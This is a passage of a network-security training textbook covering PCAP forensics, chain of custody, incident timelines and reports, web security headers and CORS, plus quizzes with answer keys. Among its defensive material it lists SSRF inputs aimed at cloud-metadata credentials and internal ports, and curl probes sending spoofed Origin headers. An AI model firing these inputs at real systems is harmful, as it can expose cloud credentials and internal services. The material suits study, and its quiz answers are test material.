| **`editcap`** | Splits huge PCAPs into chunks, trims time windows (`-A`/`-B`), or **deduplicates** (`-d`) SPAN copies | `editcap -A "2026-12-01 10:00:00" -B "2026-12-01 10:15:00" full.pcap slice.pcap` |
| **`mergecap`** | Merges multiple sensor captures chronologically (`-w`) | `mergecap -w combined.pcapng dmz.pcapng core.pcapng` |
| **`dumpcap`** | High-speed lightweight capture binary used by Wireshark without GUI bloat | `dumpcap -i eth0 -b filesize:102400 -b files:10 -w /evidence/cap.pcapng` |
| **`tshark`** | CLI filtering, stream ASCII reconstruction, and **`--export-objects`** (`http`, `smb`, `imf`) | `tshark -r evidence.pcapng --export-objects smb,./carved_smb/` |
| **`NetworkMiner`** | GUI/CLI NFAT automatically reassembling hosts, credentials, images, certs & carved files | Fast drag-and-drop visual artifact triage |

### Verifying Carved Files & Magic Bytes
Attackers frequently name a Windows PE executable `logo.png` or `invoice.pdf` (`Content-Type: image/jpeg`)! Never trust extensions or HTTP `Content-Type`—inspect **File Magic Bytes** using Linux `file` (`MZ` `4D 5A` for PE `.exe`/`.dll`, `%PDF-` for PDF, `PK\x03\x04` for ZIP/DOCX) and compute `sha256sum` **before** uploading hashes (not private files!) to threat intel.
- *Chunked / Compressed HTTP Transfers:* Remember to inspect **uncompressed/reassembled** HTTP streams—`tshark --export-objects http` automatically handles `gzip` decompression and `Transfer-Encoding: chunked` reassembly!

> **SAMJHO (Hinglish)**
> Agar ek 5 GB ki PCAP file mile to Wireshark hang ho jayega! Pehle **`capinfos`** se stats dekho -> **`editcap -A/-B`** se sirf incident ke 15 minute ka chhota slice kaato -> **`tshark --export-objects http/smb`** se saari transferred files bahar nikalo -> aur **`file`** command se magic bytes check karo (`MZ` dikha to `.png` ke bhes mein `.exe` virus hai)!

---

## 78.2 Evidence Preservation, Order of Volatility & Chain of Custody (P4-189, P4-192 to P4-201)

### The Golden Rules of Forensic Integrity
1. **Never Analyze the Original Evidence!** Hash (`SHA-256`) at exact acquisition, store the original read-only inside **write-protected / WORM immutable storage** (`MFA + restricted ACL`), and perform all Wireshark/tshark/Zeek analysis strictly on a **verified working copy**!
2. **Chain-of-Custody Log (Every Transfer Tracked):** Record **Evidence ID**, Collector identity, Source system/interface, UTC start/end time, Acquisition tool & version, **SHA-256 hash**, Storage location/seal ID, and **every transferor -> recipient + date/time + purpose** (`witness/signature`).
3. **Custody Failure Handling:** If a hash mismatches or an unexplained custody gap occurs, **quarantine** the copy, preserve the original, document the discrepancy transparently, notify the incident lead, and re-acquire if source data still exists—**never silently fake or patch a log!**

### Order of Volatility for Live Network Evidence (Collect Fastest-Vanishing First!)
1. **Live active socket tables & firewall/NAT connection states** (`ss -tulnap`, `Get-NetTCPConnection`, `conntrack -L`, firewall session table — disappear in milliseconds/seconds!)
2. **Live packet captures** (`tcpdump` / `pktmon` / Cloud Traffic Mirror)
3. **ARP/Neighbor caches, Routing tables & Local DNS caches** (`ip neigh`, `ipconfig /displaydns` — age out in minutes!)
4. **Cloud ephemeral flow/API logs & SIEM buffers** (subject to short retention windows — export with pagination & verify cloud service timestamps!)
5. **Disk-persisted PCAP ring buffers & log archives**

> **SECURITY LINK — Encrypted Traffic & Legal Minimization:**
> Without authorized TLS inspection or an endpoint SSLKEYLOGFILE (`SSLKEYLOGFILE` env var in authorized debugging), TLS 1.3 payloads remain opaque—never fabricate payload conclusions from encrypted bytes! Also maintain **data minimization & PII redaction** on shared analyst working copies when employee personal banking/medical traffic appears in corporate captures.

---

## Lab 78.1: Forensically Acquire, Hash, Slice & Carve an Incident PCAP

```bash
# 1. Verify original evidence SHA-256 & capture metadata
sha256sum raw_evidence.pcapng | tee evidence_manifest.sha256
capinfos raw_evidence.pcapng

# 2. Make read-only original & create working copy
chmod 444 raw_evidence.pcapng
cp raw_evidence.pcapng working_copy.pcapng

# 3. Slice exact 10-minute incident window, deduplicate, and carve HTTP/SMB files
editcap -d -A "2026-12-12 09:55:00" -B "2026-12-12 10:05:00" working_copy.pcapng incident_slice.pcapng
mkdir -p carved_http carved_smb
tshark -r incident_slice.pcapng --export-objects http,./carved_http
tshark -r incident_slice.pcapng --export-objects smb,./carved_smb

# 4. Inspect real file magic & hash carved artifacts safely
file ./carved_http/* ./carved_smb/* 2>/dev/null
sha256sum ./carved_http/* ./carved_smb/* 2>/dev/null
```

---

## Common Mistakes

1. Opening and modifying/saving filters directly over the **original evidence PCAP** without preserving a read-only SHA-256 original first—destroying court admissibility!
2. Trusting `.jpg` or `image/png` Content-Type labels on exported HTTP objects without checking magic bytes (`file` command).
3. Capturing disk files first while forgetting **volatile DNS caches (`ipconfig /displaydns`), ARP tables, and live firewall NAT state tables** before they age out.

---

## Chapter 78 Summary

- Master `capinfos`, `editcap` (slicing/deduplicating), `mergecap`, `dumpcap`, `tshark --export-objects`, and `NetworkMiner` for scalable PCAP forensics.
- Always verify **file magic bytes** (`MZ`, `%PDF`, `PK`) alongside `SHA-256` hashes on carved objects.
- Protect admissibility via **SHA-256 hashing at every handoff**, **read-only original + WORM storage**, documented **Chain-of-Custody records**, and strict **Order of Volatility** collection.

> **SAMJHO (Hinglish)**
> Network Forensics & Chain of Custody mein 3 golden laws yaad rakhna:
> 1. **Kabhi original evidence file par kaam mat karo** — pehle `SHA-256` hash lo, original ko read-only/WORM vault mein lock karo, aur hamesha **working copy** par analysis karo!
> 2. **Volatility Order:** Sabse pehle wo collect karo jo turant udd jaata hai (**live sockets -> NAT table -> ARP/DNS cache -> live logs**)!
> 3. **Hash mismatch / Custody gap** ho to chhupao mat — quarantine karke incident lead ko report karo!

---

## Chapter 78 Questions

### Section A: Multiple Choice
1. Which CLI tool lets a forensic analyst extract a clean 10-minute time slice (`-A` / `-B`) and remove duplicate SPAN packets (`-d`) from a 4 GB PCAP before opening Wireshark?
   A. `mergecap`
   B. **`editcap`**
   C. `ipconfig`
   D. `traceroute`
2. During live incident acquisition, which network artifact is **most volatile** and must be captured BEFORE rebooting or waiting hours?
   A. Archived cold SIEM logs from 30 days ago
   B. **Live socket states (`ss`/`Get-NetTCPConnection`), active firewall NAT table, ARP cache, and volatile DNS cache**
   C. Firewall rule backup PDF
   D. SSL root certificate store
3. When hashing forensic network evidence to prove integrity across acquisition, transfer, and storage in court, which algorithm is standard today?
   A. CRC32
   B. MD5 only
   C. **SHA-256**
   D. Base64

### Section B: Short Answer
1. Why must analysts inspect **magic bytes** (`file` / hex header) on carved HTTP objects instead of trusting the filename extension or HTTP `Content-Type` header?
2. What must be documented immediately if a transferred evidence PCAP fails its **SHA-256** verification check?

### Section C: Scenario
1. An analyst captures `suspect.pcap` on a compromised Linux webserver, runs `tshark` directly, edits comments inside the same file, and emails it unhashed to legal counsel. Identify 3 chain-of-custody errors made here.

### Section D: Practical
1. Write two commands to (a) export all SMB-transferred files from `lateral.pcapng` into `./smb_files` and (b) verify their true file types and SHA-256 hashes.

### Answer Key
- **Section A:** 1-B, 2-B, 3-C
- **Section B:** (1) Attackers routinely spoof MIME headers (`image/png`) and filenames (`.jpg`) to sneak Windows PE executables (`4D 5A` / `MZ`) past basic filters. (2) Quarantine the corrupted copy, do not analyze/present it as valid, preserve the original, document the mismatch in the custody log, notify the incident lead, and re-acquire if possible.
- **Section C:** (1) Failed to compute/record `SHA-256` hash at acquisition; (2) Modified the **original evidence** instead of creating a read-only original + working copy; (3) Sent evidence over unencrypted/unlogged channel without a formal Chain-of-Custody transfer record (`transferor`, `recipient`, `timestamp`, `hash`).
- **Section D:** (a) `tshark -r lateral.pcapng --export-objects smb,./smb_files` (b) `file ./smb_files/* && sha256sum ./smb_files/*`

---

# Chapter 79: PCAP Attack Reconstruction, Alert Validation and Incident Reporting

Modules 95 & 96  |  Index topics P4-202 to P4-221

### Chapter Overview

A single alert is rarely the whole intrusion. Tier-2 SOC analysts and Incident Responders must weave fragmented PCAP streams, DNS lookups, HTTP requests, SMB connections, and endpoint events into a unified **Attack Timeline**—calculating **Dwell Time**, assessing **Blast Radius**, issuing surgical **Containment & Remediation** steps, and writing crisp **Executive & Technical Incident Reports** followed by **Post-Incident Reviews (Lessons Learned)**.

After this chapter you will be able to:

- Reconstruct an end-to-end cyber kill chain from PCAP: **Initial Access -> DNS/Web Download -> Malware Delivery -> C2 Beaconing -> Lateral Movement -> Data Exfiltration**.
- Account for **timeline normalization traps** (clock skew, UTC conversion, sensor ingestion delay, capture gaps/truncation).
- Perform disciplined **Alert Validation & Triage** (expected vs suspicious behavior, asset criticality, privilege, blast radius).
- Calculate **First Malicious Event (`T0`)**, **Detection Time**, **Dwell Time**, **Containment Time**, and **Recovery Time**.
- Draft complete **Containment / Eradication / Recovery** plans, **Incident Reports**, and **Post-Incident Review (PIR)** control-gap fixes.

Prerequisites: Chapters 68 (Lateral Movement), 72 (Exfil/Beacons), and 78 (PCAP Forensics & Chain of Custody).

---

## 79.1 Reconstructing the Attack Kill Chain from PCAP (P4-202 to P4-211)

When handed an intrusion PCAP + SIEM alert, never jump straight to conclusions—reconstruct the causal sequence strictly using timestamped wire facts:

| Kill-Chain Phase | Wire Evidence in PCAP / Logs | Common False-Inference Trap |
| :--- | :--- | :--- |
| **1. Initial Access** | External scan (`SYN` sweep), exploit `HTTP POST` (e.g., `200`/`500` followed by outbound shell), VPN brute-force success, or phishing click (`Referer` + redirect chain) | **Trap:** Confusing failed external exploit scans with successful compromise! Look for **subsequent outbound callbacks or payload drops**! |
| **2. Malware Delivery** | DNS query -> HTTP `GET` (`executable`/script/`zip`), **MIME mismatch** (`image/png` containing `MZ`), carved hash matching Threat Intel | **Caveat:** Network PCAP proves file *transfer*, **not execution** — confirm execution via endpoint EDR / Sysmon `1` / `4688`! |
| **3. Command & Control (C2)** | First callback after delivery, periodic HTTP/DNS/TLS beacons, fallback domains, long-lived TCP session | **Trap:** Checking only 5 minutes misses 30-minute beacons |
| **4. Lateral Movement** | Internal `SMB 445` (`ADMIN$`), `RDP 3389`, `WinRM 5985`, `LDAP` AD queries, `SSH 22` fan-out from initial victim IP | Missing non-default admin ports or SOCKS pivots |
| **5. Data Exfiltration** | Archive staging + asymmetric outbound byte spike (`HTTP POST`, DNS tunnel, `rclone` to cloud storage, off-hours TLS) | Failing to capture internal source-to-destination graph across all compromised hosts |

> **SAMJHO (Hinglish)**
> Interview mein agar panel bole *"Walk me through how you reconstruct an incident from a PCAP"*, to ye 5-step timeline order bolna:
> **Initial Access (exploit/phish) -> DNS & HTTP/SMB Delivery (carve + SHA-256) -> First C2 Callback / Beaconing -> East-West Lateral Movement (`445`/`5985`/`3389`) -> Outbound Data Exfiltration!** Aur hamesha clear bolna: **PCAP sirf file download prove karta hai, file execute hui ya nahi wo Endpoint (Sysmon/EDR) se verify karte hain!**

---

## 79.2 Alert Validation, Scope, Dwell Time & Containment (P4-212 to P4-217)

### Triage Prioritization Matrix
1. **Asset Criticality & Exposure:** Domain Controller / Payment DB / Internet-facing bastion > isolated printer!
2. **User Privilege:** Domain Admin / Cloud IAM Admin > standard guest user.
3. **Active Compromise & Blast Radius:** Check **First-Seen & Last-Seen** across all peer hosts (`Did 1 laptop get phished, or did 12 servers authenticate with that stolen token?`).

### Key Incident Timeline Metrics
- **`T0` (First Malicious Event):** Earliest confirmed exploit/phish delivery timestamp (`UTC`).
- **`T1` (Detection Time):** When SOC alert fired. **`Dwell Time = T1 - T0`**.
- **`T2` (Containment Time):** When host isolation / token revocation / IP-domain block stopped attacker action.
- **`T3` (Eradication & Recovery Time):** Persistence removed (scheduled tasks, web shells, SSH keys), patched, passwords rotated, validated clean before reconnecting.

---

## 79.3 Incident Report Structure & Post-Incident Review (P4-218 to P4-221)

Every formal Tier-2/IR handoff report must cleanly separate **Executive Summary** (business impact, non-technical risk, current containment status) from **Technical Analysis**:

1. **Executive Summary:** 3–5 sentences on what happened, business impact, and whether contained.
2. **Scope & Affected Assets:** Hostnames, IPs, compromised accounts, data classification touched.
3. **UTC Chronological Timeline:** `Timestamp | Source (PCAP frame # / Log) | Event | Confidence Level`.
4. **Root Cause & Technical Evidence:** SHA-256 hashes, malicious IPs/domains, reproduced `tshark`/SPL filter expressions, and honest **limitations/gaps** (e.g., encrypted TLS payloads not inspected).
5. **Containment, Eradication & Recovery Actions Taken + Remaining Owners/Deadlines.**
6. **Post-Incident Review (PIR / Lessons Learned):** Blameless audit of **detection gaps**, **control gaps** (e.g., SMB not segmented, IMDSv1 enabled), **runbook delays**, and concrete preventive engineering tickets with owners and target dates.

---

## Lab 79.1: Build a Reproducible Timeline Table from PCAP + Logs

```bash
# Extract key timeline milestones in sorted UTC chronological order from an attack PCAP:
# 1. Initial HTTP POST exploits, DNS queries, and SMB lateral targets in one clean timestamped view
tshark -r attack_chain.pcap -Y "http.request || dns.flags.response==0 || (tcp.flags.syn==1 && tcp.flags.ack==0 && (tcp.dstport==445 || tcp.dstport==3389))" \
  -T fields -e frame.number -e frame.time_utc -e ip.src -e ip.dst -e tcp.dstport -e dns.qry.name -e http.request.method -e http.request.uri | head -n 40
```

---

## Common Mistakes

1. Confusing a noisy failed external exploit attempt (`404`/`403` blocked) with a true positive compromise—always check whether post-exploitation callbacks or endpoint execution followed!
2. Leaving out **Blast Radius / Peer Host Checks**—containing only Patient Zero while leaving two other machines where the attacker already moved laterally!
3. Writing vague incident reports (*"Malware happened at 3pm"*) without **UTC timestamps, SHA-256 hashes, frame numbers, and reproducible filter queries**.

---

## Chapter 79 Summary

- PCAP attack reconstruction traces **Initial Access -> Delivery -> C2 -> Lateral Movement -> Exfiltration** chronologically in UTC, explicitly noting endpoint correlation needed to prove execution.
- Calculate **Dwell Time** (`Detection - First Malicious Event`) and scope full **Blast Radius** across accounts and adjacent hosts before declaring containment.
- Deliver structured **Executive + Technical Incident Reports** backed by reproducible queries/hashes and run **blameless Post-Incident Reviews** to close control and detection gaps.

> **SAMJHO (Hinglish)**
> Incident Report & Triage ke 3 golden rules yaad rakho:
> 1. **Blast Radius check:** Sirf ek machine isolate karke mat rukna — dekho us compromised account se kaunse aur servers par `4624` / SMB / SSH gaya!
> 2. **Dwell Time = Detection Time minus First Malicious Event (`T1 - T0`)**.
> 3. **Blameless PIR (Lessons Learned):** Incident khatam hone par ye zaroor likho ki detection/firewall/runbook mein kya gap tha aur uska fix ticket kis owner ko assign hua!

---

## Chapter 79 Questions

### Section A: Multiple Choice
1. In an incident timeline, initial phishing payload execution occurred on **Dec 01 at 09:00 UTC**, the SIEM alerted on **Dec 04 at 09:00 UTC**, and SOC isolated the host at **Dec 04 at 09:45 UTC**. What was the attacker's **Dwell Time**?
   A. 45 minutes
   B. **72 hours (3 days)**
   C. 72 hours 45 minutes
   D. 30 minutes
2. A PCAP proves an employee workstation downloaded `update.exe` (`SHA-256: abc...`) via HTTP `200 OK`. Can network PCAP forensics alone prove the malware actually *executed* on the workstation?
   A. Yes, HTTP 200 always proves execution
   B. **No — PCAP proves file transfer only; execution must be confirmed using endpoint telemetry (Sysmon Event ID 1 / Windows 4688 / EDR) or subsequent C2 network callbacks**
   C. Only if using UDP
   D. Yes, if TCP FIN was sent
3. Which step comes **immediately** during Containment vs Eradication when an attacker is actively moving laterally via a compromised user account?
   A. Wait 48 hours for Post-Incident Review
   B. **Network-isolate affected hosts, disable the compromised account, and revoke active sessions/tokens** while preserving volatile evidence
   C. Delete all SIEM logs
   D. Reboot the Domain Controller immediately

### Section B: Short Answer
1. Why must every incident report explicitly state **Limitations / Uncertainty** (such as uninspected TLS 1.3 flows or missing retention windows)?
2. What is the difference between **Containment** and **Eradication**?

### Section C: Scenario
1. Your SOC receives a Suricata alert for `Cobalt Strike HTTP Beacon` from `10.5.3.12` at `14:00 UTC`. PCAP shows `10.5.3.12` downloaded `invoice.zip` at `13:40 UTC`, started beaconing at `13:42 UTC`, and sent `SMB 445` connections to `10.5.3.20` and `10.5.3.30` at `13:55 UTC`. If an analyst isolates ONLY `10.5.3.12` and closes the ticket, what huge mistake was made?

### Section D: Practical
1. Write a `tshark` one-liner outputting `frame.number`, `frame.time_utc`, `ip.src`, `ip.dst`, and `http.request.uri` for all HTTP requests in `case.pcap`.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) Accurate forensic reporting never guesses unseen encrypted payloads or missing logs; stating gaps protects legal credibility and flags telemetry improvements for PIR. (2) **Containment** stops ongoing damage/spread immediately (isolate host, block C2, disable account); **Eradication** completely removes root persistence (malware binaries, scheduled tasks, web shells, rogue SSH keys, patched flaw).
- **Section C:** **Incomplete Blast Radius Scoping!** The attacker already moved laterally via SMB `445` to `10.5.3.20` and `10.5.3.30` at `13:55 UTC`. Those target servers must also be investigated, triaged for service creation (`7045`), and contained before declaring recovery.
- **Section D:** `tshark -r case.pcap -Y "http.request" -T fields -e frame.number -e frame.time_utc -e ip.src -e ip.dst -e http.request.uri`

---

# Chapter 80: Secure Web Communication (HTTPS, HSTS, Security Headers and CORS)

Module 97  |  Index topics P4-222 to P4-231

### Chapter Overview

HTTPS encrypts traffic in transit, yet weak TLS hygiene, missing **HSTS** (`Strict-Transport-Security`), missing framing/content headers (`CSP`, `X-Content-Type-Options`), and misconfigured **CORS (Cross-Origin Resource Sharing)** leak user sessions and API tokens right through encrypted channels! SOC analysts, AppSec testers, and Incident Responders inspect response headers daily to spot downgrade exposures, XSS-amplifying misconfigs, and cross-origin credential theft.

After this chapter you will be able to:

- Audit **TLS deployment hygiene**: TLS `1.2`/`1.3` only, **Forward Secrecy (`ECDHE`)**, OCSP stapling, Certificate Transparency (CT), and ALPN (`h2`).
- Explain **HSTS (`Strict-Transport-Security`)**: `max-age`, `includeSubDomains`, `preload`, and why the **first visit (`TOFU`)** still needs preloading to stop SSL-stripping!
- Verify core security headers: **`Content-Security-Policy` (`CSP` / `frame-ancestors`)**, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `Cache-Control`, and `Secure`/`HttpOnly`/`SameSite` cookies.
- Explain the **Same-Origin Policy (`scheme + host + port`)** and **CORS** request/preflight flow (`OPTIONS`, `Origin`, `Access-Control-Allow-Origin`).
- Spot **dangerous CORS misconfigurations** (`Reflected Origin` + `Access-Control-Allow-Credentials: true`, **`Origin: null`** trust, loose subdomain regex) and verify them via `curl` & logs.

Prerequisites: Chapters 25 (TLS) and 47 (Advanced HTTP).

---

## 80.1 TLS Hygiene, HSTS & Browser Security Headers (P4-222 to P4-225, P4-229)

| Control / Header | Secure Configuration | Attack Prevented / What Goes Wrong Without It |
| :--- | :--- | :--- |
| **TLS Policy** | Only TLS `1.2` + `1.3` with **`ECDHE`** (Forward Secrecy) | Without ECDHE, stealing the server private key later decrypts **all** recorded historical PCAPs! Weak TLS 1.0/1.1/RC4 allows downgrade attacks |
| **HSTS** | `Strict-Transport-Security: max-age=31536000; includeSubDomains; preload` | Stops **SSL-stripping** MITM (attacker downgrading initial `http://` link); **`preload`** embeds the site inside Chrome/Firefox so even the *very first visit* never sends plaintext HTTP! |
| **CSP (`Content-Security-Policy`)** | Restricts script sources (`default-src 'self'`) & `frame-ancestors 'none'` | Mitigates XSS execution and **Clickjacking** |
| **`X-Content-Type-Options`** | `nosniff` | Stops browser MIME-sniffing an uploaded `.txt` into executable JavaScript |
| **Cookie Flags** | `Secure; HttpOnly; SameSite=Lax` (or `Strict`) | **`HttpOnly`** blocks JS `document.cookie` theft via XSS; **`Secure`** blocks HTTP cleartext leak; **`SameSite`** blocks CSRF! |

> **SAMJHO (Hinglish)**
> Interview mein 2 browser security gems zaroor yaad rakhna:
> 1. **HSTS** tabhi tak kaam karta hai jab browser ko ek baar HTTPS par wo header mil jaye (**first-visit gap!**) — isliye **`preload`** list mein dalna zaroori hai taaki pehli baar bhi user plaintext `http://` par na ja sake!
> 2. **Forward Secrecy (`ECDHE`)** ka matlab hai: agar kal ko hacker server ki private SSL key chura bhi le, to wo purane record kiye hue encrypted PCAPs ko **decrypt nahi kar payega**!

---

## 80.2 Same-Origin Policy (SOP) & Dangerous CORS Misconfigurations (P4-226 to P4-228)

The browser's **Same-Origin Policy (SOP)** enforces isolation by the exact **3-tuple `(scheme, host, port)`**:
- `https://app.corp.com:443` and `http://app.corp.com:80` are **different origins** (different scheme + port!).
- `https://api.corp.com` and `https://app.corp.com` are **different origins** (different host!).

**CORS (`Cross-Origin Resource Sharing`)** selectively relaxes SOP using HTTP headers so trusted frontend origins can call an API:
- Browser sends `Origin: https://app.corp.com` (and sends an **`OPTIONS` preflight** before non-simple requests like `PUT`/`DELETE` or custom `Authorization` headers).
- Server responds with `Access-Control-Allow-Origin` (`ACAO`) and `Access-Control-Allow-Credentials` (`ACAC`).

### Three Critical CORS Exploits SOC & AppSec Must Catch!

| Misconfiguration | Server Response Headers | Impact / Why It's Critical |
| :--- | :--- | :--- |
| **1. Arbitrary Reflected `Origin` + Credentials** | `Access-Control-Allow-Origin: https://evil.com` + **`Access-Control-Allow-Credentials: true`** | Any website `evil.com` opened by a logged-in victim can silently fetch victim's `/api/me` PII, API keys, or CSRF tokens across origins! |
| **2. Trusting `Origin: null`** | `Access-Control-Allow-Origin: null` + `ACAC: true` | Attackers trigger `Origin: null` using sandboxed `<iframe sandbox>` on any site, stealing authenticated responses! |
| **3. Regex Prefix/Suffix Bypass** | Accepts `https://corp.com.evil.com` or `https://evilcorp.com` | Bypasses weak origin allowlists (`endsWith("corp.com")`) |

*Note on Wildcard `*`:* Browsers forbid combining `Access-Control-Allow-Origin: *` with `Access-Control-Allow-Credentials: true` (protects cookies unless the server **dynamically reflects** the attacker's `Origin`!). Also remember: **`Vary: Origin`** is mandatory when dynamically reflecting valid origins so CDNs don't cache one origin's CORS header for everyone!

---

## 80.3 Testing & Monitoring Web Security Headers (P4-230, P4-231)

```bash
# 1. Test TLS versions, HSTS, and Security Headers via curl
curl -sI https://app.lab.local | grep -iE "strict-transport|content-security|x-content-type|x-frame|set-cookie"

# 2. Test for Dangerous Reflected Origin + Credentials CORS Misconfiguration!
curl -sI -H "Origin: https://evil-probe.test" https://api.lab.local/v1/profile | grep -i "access-control"

# 3. Test for Origin: null Trust Flaw!
curl -sI -H "Origin: null" https://api.lab.local/v1/profile | grep -i "access-control"
```

### SOC Detection Signals
- Spike in `OPTIONS` preflights or requests carrying unexpected external `Origin:` headers (`Origin: https://evil...`) against authenticated `/api/` endpoints.
- HTTP-to-HTTPS redirect drops, expired certificate alerts, or TLS handshake failures (`alert 40/42/48` in `eve.json` / `ssl.log`).

---

## Lab 80.1: Audit Live TLS Hygiene & CORS Reflections Safely

```bash
# 1. Verify if legacy weak TLS 1.0 / 1.1 is rejected by target server
openssl s_client -connect app.lab.local:443 -tls1 2>&1 | grep -iE "protocol|error|alert"
openssl s_client -connect app.lab.local:443 -tls1_3 2>&1 | grep -iE "Protocol|Cipher"

# 2. Inspect reverse proxy / access logs for suspicious cross-origin probes (`Origin != Host`)
awk -F'"' '$4 ~ /evil|null/ {print $1, $4}' /var/log/nginx/access.log | head -n 20
```

---

## Common Mistakes

1. Believing `Access-Control-Allow-Origin: *` with `Allow-Credentials: true` works, or forgetting that **reflecting arbitrary `Origin`** alongside `ACAC: true` completely breaks Same-Origin protection!
2. Assuming CORS stops server-side requests (`curl` / Python / CSRF form POSTs) — **CORS is only enforced by browsers**; it is NOT a substitute for CSRF tokens or backend authorization!
3. Enabling HSTS on `app.corp.com` without `includeSubDomains` or `preload`, leaving first-time visits and subdomains open to SSL-stripping.

---

## Chapter 80 Summary

- Enforce **TLS 1.2/1.3 with ECDHE Forward Secrecy**, **HSTS (`max-age + includeSubDomains + preload`)**, **`CSP`**, `nosniff`, and **`Secure; HttpOnly; SameSite`** cookies.
- **Same-Origin Policy** locks `(scheme, host, port)`; **CORS** misconfigurations (`Reflected Origin` or `Origin: null` paired with `Access-Control-Allow-Credentials: true`) let malicious sites read private authenticated API data.
- Test origins with `curl -H "Origin: ..."` and monitor proxy logs for unexpected external `Origin` hits and certificate/TLS anomalies.

> **SAMJHO (Hinglish)**
> CORS misconfiguration sabse common high-severity bug hai: agar API response mein **`Access-Control-Allow-Origin` attacker ka Origin reflect kare (ya `null` accept kare) AND `Access-Control-Allow-Credentials: true` ho**, to koi bhi external website logged-in user ka private API data chura sakti hai! Aur hamesha yaad rakho: **CORS sirf browser par chalta hai, server-side `curl`/CSRF ko CORS nahi rokta!**

---

## Chapter 80 Questions

### Section A: Multiple Choice
1. Which HTTP response header combination represents a critical **CORS credentialed data theft** vulnerability?
   A. `Access-Control-Allow-Origin: https://trusted.corp.com` + `Access-Control-Allow-Credentials: false`
   B. Reflecting arbitrary `Origin: https://attacker.com` (or `null`) + **`Access-Control-Allow-Credentials: true`**
   C. `X-Content-Type-Options: nosniff`
   D. `Strict-Transport-Security: max-age=31536000`
2. Why does **Forward Secrecy (`ECDHE`)** protect past network captures even if an attacker later steals the web server's TLS private certificate key?
   A. ECDHE blocks all port 443 traffic
   B. Each TLS session negotiates a unique ephemeral symmetric session key that cannot be derived retroactively from the server's static RSA/ECDSA private key
   C. ECDHE compresses payloads with gzip
   D. ECDHE disables client IP logging
3. Which browser origin pair shares the **exact same origin** under the Same-Origin Policy?
   A. `https://corp.com` and `http://corp.com`
   B. `https://app.corp.com` and `https://api.corp.com`
   C. `https://corp.com/login` and `https://corp.com/api/profile`
   D. `https://corp.com:443` and `https://corp.com:8443`

### Section B: Short Answer
1. Explain the **HSTS First-Visit Gap** and how the **`preload`** directive solves it.
2. What is the difference between cookie flags **`HttpOnly`** and **`Secure`**?

### Section C: Scenario
1. A developer asks: *"Our API returns `Access-Control-Allow-Origin: https://app.corp.com` so nobody else can send state-changing POST requests from malicious sites — do we still need CSRF tokens?"* Give the accurate security answer.

### Section D: Practical
1. Write two `curl` commands to test `https://api.target.local/v1/user` for (a) reflected arbitrary Origin and (b) `null` origin trust.

### Answer Key
- **Section A:** 1-B, 2-B, 3-C
- **Section B:** (1) On a user's very first visit before receiving HSTS, typing `example.com` defaults to `http://`, allowing an on-path MITM to intercept/strip the redirect; HSTS **`preload`** hardcodes the domain inside browser binaries so HTTPS is used even on visit #1. (2) `HttpOnly` prevents JavaScript (`document.cookie`) from reading the cookie during XSS; `Secure` instructs browsers to send the cookie *only* over encrypted HTTPS.
- **Section C:** **Yes, you still need CSRF tokens and `SameSite` cookies!** CORS only stops *reading* cross-origin responses in JavaScript; browsers still execute simple cross-origin form `POST`s (and non-CORS clients like `curl` ignore CORS completely!).
- **Section D:** (a) `curl -sI -H "Origin: https://evil.test" https://api.target.local/v1/user | grep -i access-control` (b) `curl -sI -H "Origin: null" https://api.target.local/v1/user | grep -i access-control`

---

# Chapter 81: OWASP Network-Web Attacks and API Security for SOC (SSRF, Smuggling, BOLA, JWT)

Modules 98 & 99  |  Index topics P4-232 to P4-251

### Chapter Overview

Attackers routinely cross the boundary from Layer 7 web requests straight into internal network infrastructure. Through **SSRF (Server-Side Request Forgery)** they pivot into `127.0.0.1` and cloud metadata (`169.254.169.254`); through **HTTP Request Smuggling (`CL.TE` / `TE.CL`)** and **Host Header Poisoning** they exploit parser disagreements between reverse proxies and backends; and through **API flaws (BOLA/IDOR, Mass Assignment, JWT `alg` confusion, Injection)** they dump entire databases using valid tokens.

After this chapter you will be able to:

- Trace **Web Trust Boundaries** and URL/HTTP parser disagreements between CDN/proxy and origin servers.
- Detect and mitigate **SSRF** (targeting `127.0.0.1`, RFC 1918, `169.254.169.254`, `file://` handlers, DNS rebinding).
- Explain **HTTP Request Smuggling (`CL.TE`, `TE.CL`, `TE.TE`)**, **Host Header Injection** (password-reset poisoning), **CRLF Response Splitting**, **Open Redirects**, **Clickjacking (`frame-ancestors` / `X-Frame-Options`)**, and **CSRF**.
- Identify API OWASP Top risks: **BOLA / IDOR**, **BFLA**, **Mass Assignment**, **Excessive Data Exposure**, and **API Injection** (SQLi, Command Injection, Path Traversal).
- Audit **JWT security (`alg: none`, RS256->HS256 confusion, `kid` injection, missing `exp`/`aud`/`iss` validation)** and API rate/abuse anomalies in SIEM logs.

Prerequisites: Chapters 47–49 (HTTP, APIs, Proxies) and 53 (Cloud IMDSv2).

---

## 81.1 SSRF, HTTP Request Smuggling & Host Header Attacks (P4-232 to P4-241)

### 1. Server-Side Request Forgery (SSRF)
Whenever an app takes a user-supplied URL (`?avatar_url=https://...` or webhook URL) and fetches it *from the backend server*, attackers aim that fetch inward:
- `http://127.0.0.1:8080/admin` (bypasses external firewall!)
- `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (steals AWS/Azure/GCP cloud credentials!)
- `http://10.0.2.50:6379/` (scans internal Redis/Elastic ports behind the DMZ!)
- **Defenses:** Strict domain/IP allowlist *after* DNS resolution (blocking `127.0.0.0/8`, `10/8`, `172.16/12`, `192.168/16`, `169.254.0.0/16`), **disable HTTP redirects** (`Location: http://169.254.169.254` bypass!), enforce **IMDSv2**, and egress firewall blocks from app tier.

### 2. HTTP Request Smuggling (`CL.TE` vs `TE.CL`)
Occurs when a frontend reverse proxy and backend server disagree on where an HTTP/1.1 request ends:
- **`CL.TE`:** Frontend uses **`Content-Length`**, Backend uses **`Transfer-Encoding: chunked`**. Attacker sends both headers; backend processes the leftover smuggled second request (`GET /admin...`) prepended onto the *next legitimate victim's request*—hijacking sessions or bypassing proxy ACLs!
- **`TE.CL`:** Frontend uses `Transfer-Encoding`, Backend uses `Content-Length`.
- *Fix:* Normalize HTTP/1.1 strictly (reject ambiguous `CL + TE` requests) or speak **HTTP/2** end-to-end where binary frame lengths eliminate ambiguity (disable HTTP/2 downgrade!).

### 3. Host Header Injection, CRLF, Open Redirects & Framing
| Attack | Mechanism | SOC Log / Payload Clues |
| :--- | :--- | :--- |
| **Host Header / `X-Forwarded-Host` Poisoning** | App generates password-reset links using untrusted `Host:` header | Logs show `Host: evil.com` or dual `Host` headers on `/forgot-password`! |
